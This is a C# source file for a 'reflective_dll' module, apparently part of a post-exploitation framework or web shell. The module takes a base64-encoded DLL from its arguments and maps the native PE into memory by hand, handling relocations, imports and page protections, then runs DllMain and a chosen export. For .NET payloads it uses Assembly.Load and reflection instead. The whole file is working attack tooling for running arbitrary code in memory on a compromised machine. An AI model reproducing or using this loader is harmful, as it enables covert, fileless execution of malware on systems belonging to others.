using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using System.Data;
using System.Data.Common;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO.Compression;
using System.Net.Sockets;
using System.Security.Principal;
using System.CodeDom.Compiler;
using System.Security.Cryptography;
using System.Text.RegularExpressions;
using System.Web;
using System.Web.Hosting;
using System.Web.Caching;
using System.Xml;
using Microsoft.CSharp;
using Microsoft.Win32;

namespace Kx7Qm
{
    public sealed class ReflectiveDllModule
    {
        public object info(IDictionary<string, object> args)
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            bool supported = IntPtr.Size == 8 && Environment.OSVersion.Platform == PlatformID.Win32NT;
            o["success"] = true;
            o["module"] = "reflective_dll";
            o["typeName"] = "ReflectiveDllModule";
            o["processArch"] = IntPtr.Size == 8 ? "amd64" : "x86";
            o["supports"] = new string[] { "run", "inject", "load", "execute", "info" };
            o["supported"] = supported;
            o["signatures"] = new string[] { "string_string_cdecl" };
            o["reason"] = supported ? "PE64 in-memory map + DllMain attach; optional export call" : "reflective DLL loader requires Windows x64 CLR";
            return o;
        }

        public object run(IDictionary<string, object> args) { return Execute(args); }
        public object execute(IDictionary<string, object> args) { return Execute(args); }
        public object inject(IDictionary<string, object> args) { return Execute(args); }
        public object load(IDictionary<string, object> args) { return Execute(args); }

        private static object Execute(IDictionary<string, object> args)
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            string exportName = Util.StrArg(args, new string[] { "exportName", "export", "functionName", "entry" }, "").Trim();
            string signature = Util.StrArg(args, new string[] { "signature" }, "string_string_cdecl");
            string argsText = Util.StrArg(args, new string[] { "args", "argsText", "argText" }, "");
            try
            {
                byte[] data = null;
                string[] keys = new string[] { "dllBase64", "dataBase64", "dllBytes", "data", "moduleBase64", "bytes" };
                for (int i = 0; i < keys.Length; i++)
                {
                    string s = Util.StrArg(args, new string[] { keys[i] }, "").Trim();
                    if (s.Length == 0) continue;
                    try { data = Wb64.Decode(s); } catch (Exception) { }
                    if (data != null && data.Length > 0) break;
                }
                if (data == null || data.Length == 0) throw new ArgumentException("dllBase64 is required");
                if (!string.Equals(signature, "string_string_cdecl", StringComparison.OrdinalIgnoreCase))
                {
                    throw new ArgumentException("reflective_dll only supports signature string_string_cdecl");
                }
                bool isDotnet = PeMap.LooksDotnet(data);
                string log;
                string retText;
                if (isDotnet)
                {
                    log = PeMap.LoadDotnet(data, exportName, argsText, out retText);
                }
                else
                {
                    log = PeMap.LoadNative(data, exportName, argsText, out retText);
                }
                o["success"] = true;
                o["dllSize"] = (long)data.Length;
                o["exportName"] = exportName;
                o["signature"] = signature;
                o["log"] = log;
                o["returnText"] = retText;
                return o;
            }
            catch (Exception ex)
            {
                o["success"] = false;
                o["exportName"] = exportName;
                o["signature"] = signature;
                o["log"] = "";
                o["returnText"] = "";
                o["error"] = ex.GetType().Name + ": " + ex.Message;
                return o;
            }
        }
    }

    internal static class PeMap
    {
        [UnmanagedFunctionPointer(CallingConvention.Winapi)]
        private delegate bool DllMainFn(IntPtr hinst, uint reason, IntPtr reserved);

        [UnmanagedFunctionPointer(CallingConvention.Cdecl)]
        private delegate IntPtr ExportStrFn(IntPtr arg, IntPtr extra);

        public static bool LooksDotnet(byte[] pe)
        {
            try
            {
                if (pe == null || pe.Length < 0x100) return false;
                if (pe[0] != 'M' || pe[1] != 'Z') return false;
                int nt = BitConverter.ToInt32(pe, 0x3C);
                if (nt <= 0 || nt + 0x80 > pe.Length) return false;
                if (BitConverter.ToInt32(pe, nt) != 0x00004550) return false;
                int opt = nt + 24;
                int magic = BitConverter.ToUInt16(pe, opt);
                int dd = opt + (magic == 0x20B ? 112 : 96);
                if (dd + 15 * 8 > pe.Length) return false;
                int comRva = BitConverter.ToInt32(pe, dd + 14 * 8);
                int comSize = BitConverter.ToInt32(pe, dd + 14 * 8 + 4);
                return comRva != 0 && comSize != 0;
            }
            catch (Exception)
            {
                return false;
            }
        }

        private static IntPtr Add(IntPtr p, int off) { return new IntPtr(p.ToInt64() + off); }

        public static IntPtr MapImage(byte[] pe, StringBuilder log)
        {
            if (pe == null || pe.Length < 0x100 || pe[0] != 'M' || pe[1] != 'Z') throw new ArgumentException("not a PE file");
            int nt = BitConverter.ToInt32(pe, 0x3C);
            if (nt <= 0 || nt + 0x100 > pe.Length || BitConverter.ToInt32(pe, nt) != 0x00004550) throw new ArgumentException("bad PE header");
            int fileHdr = nt + 4;
            int numSections = BitConverter.ToUInt16(pe, fileHdr + 2);
            int optSize = BitConverter.ToUInt16(pe, fileHdr + 16);
            int opt = fileHdr + 20;
            int magic = BitConverter.ToUInt16(pe, opt);
            bool is64 = magic == 0x20B;
            if (!is64 && magic != 0x10B) throw new ArgumentException("unsupported optional header magic");
            long preferred = is64 ? BitConverter.ToInt64(pe, opt + 24) : BitConverter.ToInt32(pe, opt + 28);
            uint sizeOfImage = BitConverter.ToUInt32(pe, opt + 56);
            uint sizeOfHeaders = BitConverter.ToUInt32(pe, opt + 60);
            int dataDir = opt + (is64 ? 112 : 96);
            int numDirs = BitConverter.ToInt32(pe, opt + (is64 ? 108 : 92));

            IntPtr baseAddr = Win32.VirtualAlloc(new IntPtr(preferred), new UIntPtr(sizeOfImage), Win32.MEM_COMMIT | Win32.MEM_RESERVE, Win32.PAGE_READWRITE);
            if (baseAddr == IntPtr.Zero) baseAddr = Win32.VirtualAlloc(IntPtr.Zero, new UIntPtr(sizeOfImage), Win32.MEM_COMMIT | Win32.MEM_RESERVE, Win32.PAGE_READWRITE);
            if (baseAddr == IntPtr.Zero) throw new InvalidOperationException("VirtualAlloc failed: " + Marshal.GetLastWin32Error());
            Marshal.Copy(pe, 0, baseAddr, (int)Math.Min(sizeOfHeaders, (uint)pe.Length));
            int secTable = opt + optSize;
            for (int i = 0; i < numSections; i++)
            {
                int sh = secTable + i * 40;
                uint va = BitConverter.ToUInt32(pe, sh + 12);
                uint rawSize = BitConverter.ToUInt32(pe, sh + 16);
                uint rawPtr = BitConverter.ToUInt32(pe, sh + 20);
                if (rawSize == 0 || rawPtr == 0) continue;
                if (rawPtr + rawSize > (uint)pe.Length || va + rawSize > sizeOfImage) throw new ArgumentException("section out of range");
                Marshal.Copy(pe, (int)rawPtr, Add(baseAddr, (int)va), (int)rawSize);
            }
            long delta = baseAddr.ToInt64() - preferred;
            int relRva, relSize;
            Dir(pe, dataDir, numDirs, 5, out relRva, out relSize);
            if (delta != 0 && relRva != 0 && relSize != 0) ApplyRelocations(baseAddr, relRva, relSize, delta);
            int impRva, impSize;
            Dir(pe, dataDir, numDirs, 1, out impRva, out impSize);
            if (impRva != 0) ResolveImports(baseAddr, impRva, is64);
            for (int i = 0; i < numSections; i++)
            {
                int sh = secTable + i * 40;
                uint va = BitConverter.ToUInt32(pe, sh + 12);
                uint vsize = BitConverter.ToUInt32(pe, sh + 8);
                uint rawSize = BitConverter.ToUInt32(pe, sh + 16);
                uint ch = BitConverter.ToUInt32(pe, sh + 36);
                uint size = Math.Max(vsize, rawSize);
                if (size == 0) continue;
                uint prot;
                if ((ch & 0x20000000) != 0) prot = ((ch & 0x80000000) != 0) ? Win32.PAGE_EXECUTE_READWRITE : Win32.PAGE_EXECUTE_READ;
                else if ((ch & 0x80000000) != 0) prot = Win32.PAGE_READWRITE;
                else prot = Win32.PAGE_READONLY;
                uint old;
                Win32.VirtualProtect(Add(baseAddr, (int)va), new UIntPtr(size), prot, out old);
            }
            if (is64) RegisterExceptionTable(baseAddr, log);
            return baseAddr;
        }

        private static void RegisterExceptionTable(IntPtr image, StringBuilder log)
        {
            try
            {
                int nt = Marshal.ReadInt32(image, 0x3C);
                int opt = nt + 24;
                if (Marshal.ReadInt16(image, opt) != 0x20B) return;
                int numDirs = Marshal.ReadInt32(image, opt + 108);
                if (numDirs < 4) return;
                int dir = opt + 112 + 3 * 8;
                int exRva = Marshal.ReadInt32(image, dir);
                int exSize = Marshal.ReadInt32(image, dir + 4);
                if (exRva == 0 || exSize < 12) return;
                uint count = (uint)(exSize / 12);
                bool ok = Win32.RtlAddFunctionTable(Add(image, exRva), count, image);
                if (!ok) log.Append("[!] RtlAddFunctionTable 失败: " + Marshal.GetLastWin32Error() + "\n");
            }
            catch (Exception ex)
            {
                log.Append("[!] 注册异常表: " + ex.Message + "\n");
            }
        }

        private static void Dir(byte[] pe, int dataDir, int numDirs, int index, out int rva, out int size)
        {
            rva = 0; size = 0;
            if (index >= numDirs || dataDir + index * 8 + 8 > pe.Length) return;
            rva = BitConverter.ToInt32(pe, dataDir + index * 8);
            size = BitConverter.ToInt32(pe, dataDir + index * 8 + 4);
        }

        private static void ApplyRelocations(IntPtr baseAddr, int relRva, int relSize, long delta)
        {
            long p = baseAddr.ToInt64() + relRva;
            long end = p + relSize;
            while (p + 8 <= end)
            {
                uint pageRva = (uint)Marshal.ReadInt32(new IntPtr(p));
                int blockSize = Marshal.ReadInt32(new IntPtr(p), 4);
                if (blockSize < 8) break;
                int count = (blockSize - 8) / 2;
                for (int k = 0; k < count; k++)
                {
                    int raw = (int)(ushort)Marshal.ReadInt16(new IntPtr(p + 8), k * 2);
                    int type = raw >> 12;
                    int off = raw & 0xFFF;
                    IntPtr loc = new IntPtr(baseAddr.ToInt64() + pageRva + off);
                    if (type == 3)
                    {
                        uint v = (uint)Marshal.ReadInt32(loc);
                        v = (uint)((long)v + delta);
                        Marshal.WriteInt32(loc, (int)v);
                    }
                    else if (type == 10)
                    {
                        long v = Marshal.ReadInt64(loc);
                        v += delta;
                        Marshal.WriteInt64(loc, v);
                    }
                }
                p += blockSize;
            }
        }

        private static void ResolveImports(IntPtr baseAddr, int impRva, bool is64)
        {
            long desc = baseAddr.ToInt64() + impRva;
            for (;;)
            {
                int oft = Marshal.ReadInt32(new IntPtr(desc));
                int nameRva = Marshal.ReadInt32(new IntPtr(desc), 12);
                int ft = Marshal.ReadInt32(new IntPtr(desc), 16);
                if (nameRva == 0) return;
                string dllName = Marshal.PtrToStringAnsi(Add(baseAddr, nameRva));
                IntPtr h = Win32.LoadLibraryA(dllName);
                if (h == IntPtr.Zero) throw new InvalidOperationException("LoadLibrary failed: " + dllName);
                int nameTable = oft != 0 ? oft : ft;
                int step = is64 ? 8 : 4;
                int idx = 0;
                for (;;)
                {
                    long token = is64 ? Marshal.ReadInt64(Add(baseAddr, nameTable + idx * step)) : (uint)Marshal.ReadInt32(Add(baseAddr, nameTable + idx * step));
                    if (token == 0) break;
                    IntPtr fn;
                    if ((is64 && token < 0) || (!is64 && (token & 0x80000000L) != 0))
                    {
                        fn = Win32.GetProcAddressOrdinal(h, new IntPtr((int)(token & 0xFFFF)));
                    }
                    else
                    {
                        int byName = (int)(token & 0x7FFFFFFF);
                        string name = Marshal.PtrToStringAnsi(Add(baseAddr, byName + 2));
                        fn = Win32.GetProcAddress(h, name);
                    }
                    if (fn == IntPtr.Zero) throw new InvalidOperationException("unresolved import in " + dllName);
                    IntPtr slot = Add(baseAddr, ft + idx * step);
                    if (is64) Marshal.WriteInt64(slot, fn.ToInt64());
                    else Marshal.WriteInt32(slot, fn.ToInt32());
                    idx++;
                }
                desc += 20;
            }
        }

        private static IntPtr EntryPoint(IntPtr baseAddr)
        {
            int nt = Marshal.ReadInt32(baseAddr, 0x3C);
            int opt = nt + 24;
            int entryRva = Marshal.ReadInt32(baseAddr, opt + 16);
            return entryRva == 0 ? IntPtr.Zero : Add(baseAddr, entryRva);
        }

        private static IntPtr FindExport(IntPtr baseAddr, string wanted)
        {
            int nt = Marshal.ReadInt32(baseAddr, 0x3C);
            int opt = nt + 24;
            int magic = Marshal.ReadInt16(baseAddr, opt);
            int dataDir = opt + (magic == 0x20B ? 112 : 96);
            int expRva = Marshal.ReadInt32(baseAddr, dataDir);
            if (expRva == 0) return IntPtr.Zero;
            long exp = baseAddr.ToInt64() + expRva;
            int nNames = Marshal.ReadInt32(new IntPtr(exp), 24);
            int aFuncs = Marshal.ReadInt32(new IntPtr(exp), 28);
            int aNames = Marshal.ReadInt32(new IntPtr(exp), 32);
            int aOrds = Marshal.ReadInt32(new IntPtr(exp), 36);
            for (int i = 0; i < nNames; i++)
            {
                int nameRva = Marshal.ReadInt32(Add(baseAddr, aNames + i * 4));
                string name = Marshal.PtrToStringAnsi(Add(baseAddr, nameRva));
                if (name == wanted)
                {
                    short ord = Marshal.ReadInt16(Add(baseAddr, aOrds + i * 2));
                    int funcRva = Marshal.ReadInt32(Add(baseAddr, aFuncs + ord * 4));
                    return Add(baseAddr, funcRva);
                }
            }
            return IntPtr.Zero;
        }

        public static string LoadNative(byte[] dll, string exportName, string argsText, out string retText)
        {
            retText = "";
            StringBuilder log = new StringBuilder();
            IntPtr image = MapImage(dll, log);
            log.AppendLine("[*] mapped " + dll.Length + " bytes at 0x" + image.ToInt64().ToString("x"));
            IntPtr entry = EntryPoint(image);
            if (entry != IntPtr.Zero)
            {
                DllMainFn dm = (DllMainFn)Marshal.GetDelegateForFunctionPointer(entry, typeof(DllMainFn));
                IntPtr reserved = Win32.VirtualAlloc(IntPtr.Zero, new UIntPtr(64), Win32.MEM_COMMIT | Win32.MEM_RESERVE, Win32.PAGE_READWRITE);
                bool ok = dm(image, 1, reserved);
                log.AppendLine("[*] DllMain(ATTACH) = " + ok);
            }
            if (exportName != null && exportName.Length > 0)
            {
                IntPtr fn = FindExport(image, exportName);
                if (fn == IntPtr.Zero)
                {
                    log.AppendLine("[!] export not found: " + exportName);
                    return log.ToString();
                }
                ExportStrFn f = (ExportStrFn)Marshal.GetDelegateForFunctionPointer(fn, typeof(ExportStrFn));
                IntPtr pArg = Marshal.StringToHGlobalAnsi(argsText ?? "");
                try
                {
                    IntPtr rv = f(pArg, IntPtr.Zero);
                    if (rv != IntPtr.Zero) retText = Marshal.PtrToStringAnsi(rv) ?? "";
                }
                finally
                {
                    Marshal.FreeHGlobal(pArg);
                }
                log.AppendLine("[*] " + exportName + " -> " + retText);
            }
            return log.ToString();
        }

        public static string LoadDotnet(byte[] dll, string exportName, string argsText, out string retText)
        {
            retText = "";
            StringBuilder log = new StringBuilder();
            TextWriter oldOut = Console.Out;
            StringWriter capture = new StringWriter();
            try
            {
                Assembly asm = Assembly.Load(dll);
                log.AppendLine("[*] Assembly.Load OK: " + asm.FullName);
                Console.SetOut(capture);
                if (exportName == null || exportName.Length == 0)
                {
                    MethodInfo ep = asm.EntryPoint;
                    if (ep != null)
                    {
                        string[] argv = PostEx3Util.SplitArgs(argsText);
                        ParameterInfo[] ps = ep.GetParameters();
                        object[] p = ps.Length == 0 ? null : new object[] { argv };
                        object r = ep.Invoke(null, p);
                        retText = r == null ? "" : r.ToString();
                    }
                }
                else
                {
                    int dot = exportName.LastIndexOf('.');
                    if (dot > 0)
                    {
                        string typeName = exportName.Substring(0, dot);
                        string methodName = exportName.Substring(dot + 1);
                        Type t = asm.GetType(typeName, false);
                        if (t != null)
                        {
                            MethodInfo mi = t.GetMethod(methodName, BindingFlags.Public | BindingFlags.NonPublic | BindingFlags.Static | BindingFlags.Instance);
                            if (mi != null)
                            {
                                object target = mi.IsStatic ? null : Activator.CreateInstance(t);
                                ParameterInfo[] ps = mi.GetParameters();
                                object[] p = ps.Length == 1 ? new object[] { argsText } : null;
                                object r = mi.Invoke(target, p);
                                retText = r == null ? "" : r.ToString();
                            }
                        }
                    }
                }
            }
            catch (Exception ex)
            {
                log.AppendLine("[!] .NET: " + ex.GetType().Name + ": " + ex.Message);
            }
            finally
            {
                Console.SetOut(oldOut);
            }
            string cap = capture.ToString();
            if (cap.Length > 0)
            {
                log.AppendLine("[*] 控制台输出:");
                log.Append(cap);
                if (retText.Length == 0) retText = cap;
            }
            return log.ToString();
        }
    }

    public static class ExtEntry
    {
        public static void Register()
        {
            Runtime.RegisterModule("reflective_dll", new ReflectiveDllModule());
        }
    }
}
